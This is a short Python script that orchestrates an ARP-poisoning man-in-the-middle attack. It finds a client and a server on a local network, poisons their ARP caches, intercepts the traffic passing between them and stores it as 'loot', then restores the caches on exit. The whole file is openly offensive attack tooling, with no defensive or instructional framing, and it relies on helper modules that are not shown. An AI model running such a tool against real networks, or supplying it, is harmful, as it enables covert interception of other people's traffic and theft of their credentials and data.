import signal
from time import sleep
from poisoner import ArpPoisoner
from interceptor import Interceptor
from loot import LootStore

running = True

def handle_exit(signum, frame):
    global running
    running = False

def main():
    signal.signal(signal.SIGINT, handle_exit)
    signal.signal(signal.SIGTERM, handle_exit)

    loot = LootStore(base_dir="/data/loot")
    poisoner = ArpPoisoner()
    interceptor = None

    try:
        loot.log("Stage 1: Sniffing ARP requests to identify targets...")
        client_ip, server_ip = poisoner.discover_targets()
        loot.register_targets(
            client_ip, poisoner.client_mac,
            server_ip, poisoner.server_mac,
            poisoner.self_mac
        )

        loot.log("Stage 2: Poisoning ARP caches...")
        poisoner.start(interval=5)

        loot.log("Stage 3: Starting passive interception & loot persistence...")
        interceptor = Interceptor(client_ip, server_ip, poisoner.self_mac, loot)
        interceptor.start()

        while running:
            sleep(0.5)

    finally:
        loot.log("Tearing down attack...", "!")
        if interceptor:
            interceptor.stop()
        if poisoner.client_mac and poisoner.server_mac:
            poisoner.stop()
            loot.log("Victim ARP caches restored.", "+")
        loot.close()

if __name__ == "__main__":
    main()
